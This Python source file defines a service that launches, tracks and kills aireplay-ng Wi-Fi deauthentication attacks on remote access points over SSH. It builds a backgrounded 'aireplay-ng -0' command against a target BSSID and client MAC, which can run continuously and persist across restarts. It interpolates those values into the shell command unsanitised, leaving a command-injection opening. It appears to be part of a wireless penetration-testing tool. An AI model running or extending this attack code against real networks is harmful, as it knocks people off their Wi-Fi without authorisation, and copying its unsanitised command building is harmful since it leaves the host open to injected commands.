"""AireplayService — Remote aireplay-ng attack execution.

Per-session ownership. Each APSession owns its aireplay-ng processes on the remote AP.
Attacks are independent from airodump-ng lifecycle — they survive restarts.
Only explicit user action stops attacks (Requirement 7).
"""

from typing import Optional, Callable
from datetime import datetime


class AireplayService:
    """Manages aireplay-ng deauth attacks on remote APs.
    
    Owns: Remote aireplay-ng processes (one or more per session via SSH)
    Does NOT own: SSH connection, monitor interface, airodump-ng process
    
    Attack data stored in APSession.aireplay_processes dict:
    key: f"{bssid}:{client_mac}"
    value: {
        'bssid': str,
        'client_mac': str,
        'pid': int,
        'packets': int,
        'status': str,          # active | completed | failed | stopped
        'started_at': datetime,
        'last_output': str,
        'callback': callable
    }
    """
    
    def __init__(self, ssh_service, session_manager):
        self._ssh_service = ssh_service
        self._session_manager = session_manager

    def start_attack(self, ap_id: int, bssid: str, client_mac: str,
                     packets: int = 0, callback: Optional[Callable] = None) -> bool:
        """Start an aireplay-ng deauth attack on the remote AP.
        
        Args:
            ap_id: Access Point ID
            bssid: Target AP BSSID
            client_mac: Target client MAC address
            packets: Number of deauth packets (0 = continuous)
            callback: Optional status callback
            
        Returns:
            True if attack was launched successfully
        """
        session = self._session_manager.get_session(ap_id)
        if not session:
            print(f"AireplayService: No session for AP {ap_id}")
            return False

        monitor_iface = session.monitor_interface
        if not monitor_iface:
            print(f"AireplayService: No monitor interface for AP {ap_id}")
            return False

        # Prevent duplicate attacks on the same target
        key = f"{bssid}:{client_mac}"
        if key in session.aireplay_processes:
            print(f"AireplayService: Attack already exists for {key} on AP {ap_id}")
            return False

        ssh = self._ssh_service

        # Build and execute aireplay-ng command
        command = (
            f"nohup aireplay-ng -0 {packets} -a {bssid} -c {client_mac} "
            f"{monitor_iface} > /dev/null 2>&1 & echo $!"
        )
        stdout, stderr, exit_code = ssh.execute(ap_id, command)

        if exit_code == 0 and stdout and stdout.strip().isdigit():
            pid = int(stdout.strip())
            session.aireplay_processes[key] = {
                'bssid': bssid,
                'client_mac': client_mac,
                'pid': pid,
                'packets': packets,
                'status': 'active',
                'started_at': datetime.now(),
                'last_output': '',
                'callback': callback
            }
            session.touch()
            
            print(f"AireplayService: Started attack on AP {ap_id}: "
                  f"{bssid} → {client_mac} (PID: {pid}, packets: {packets})")
            return True
        else:
            print(f"AireplayService: Failed to start attack on AP {ap_id}: "
                  f"{bssid} → {client_mac}: {stderr}")
            return False

    def stop_attack(self, ap_id: int, bssid: str, client_mac: str) -> bool:
        """Stop a specific attack by BSSID and client MAC.
        
        Returns:
            True if attack was found and stopped
        """
        session = self._session_manager.get_session(ap_id)
        if not session:
            return False

        key = f"{bssid}:{client_mac}"
        attack = session.aireplay_processes.pop(key, None)
        if not attack:
            print(f"AireplayService: No attack found for {key} on AP {ap_id}")
            return False

        pid = attack['pid']
        ssh = self._ssh_service

        _, stderr, ec = ssh.execute(ap_id, f"kill {pid}")
        if ec != 0:
            print(f"AireplayService: Error killing attack (PID {pid}) on AP {ap_id}: {stderr}")

        session.touch()
        print(f"AireplayService: Stopped attack on AP {ap_id}: {bssid} → {client_mac} (PID: {pid})")
        return True

    def stop_all_for_ap(self, ap_id: int) -> int:
        """Stop all attacks for a given AP.
        
        Returns:
            Number of attacks stopped
        """
        session = self._session_manager.get_session(ap_id)
        if not session:
            return 0

        count = 0
        keys = list(session.aireplay_processes.keys())
        for key in keys:
            attack = session.aireplay_processes.get(key)
            if attack:
                bssid = attack['bssid']
                client_mac = attack['client_mac']
                if self.stop_attack(ap_id, bssid, client_mac):
                    count += 1
        
        return count

    def stop_all(self) -> int:
        """Stop all attacks across all sessions.
        
        Returns:
            Number of attacks stopped
        """
        total = 0
        for ap_id in self._session_manager.get_all_session_ids():
            total += self.stop_all_for_ap(ap_id)
        return total

    def get_attack_info(self, ap_id: int, bssid: str,
                        client_mac: str) -> Optional[dict]:
        """Get attack info for a specific target.
        
        Returns:
            Attack dict or None if not found
        """
        session = self._session_manager.get_session(ap_id)
        if not session:
            return None

        key = f"{bssid}:{client_mac}"
        return session.aireplay_processes.get(key)

    def get_all_attacks(self, ap_id: int) -> dict[str, dict]:
        """Get all attacks for an AP.
        
        Returns:
            dict of attack_key → attack_info
        """
        session = self._session_manager.get_session(ap_id)
        if not session:
            return {}
        return dict(session.aireplay_processes)

    def is_any_attack_active(self, ap_id: int) -> bool:
        """Check if an AP has any active attacks."""
        session = self._session_manager.get_session(ap_id)
        if not session:
            return False
        return len(session.aireplay_processes) > 0

    def update_attack_output(self, ap_id: int, bssid: str,
                             client_mac: str, output: str):
        """Update the last output for an attack (called from watchdog or callback)."""
        session = self._session_manager.get_session(ap_id)
        if not session:
            return

        key = f"{bssid}:{client_mac}"
        attack = session.aireplay_processes.get(key)
        if attack:
            attack['last_output'] = output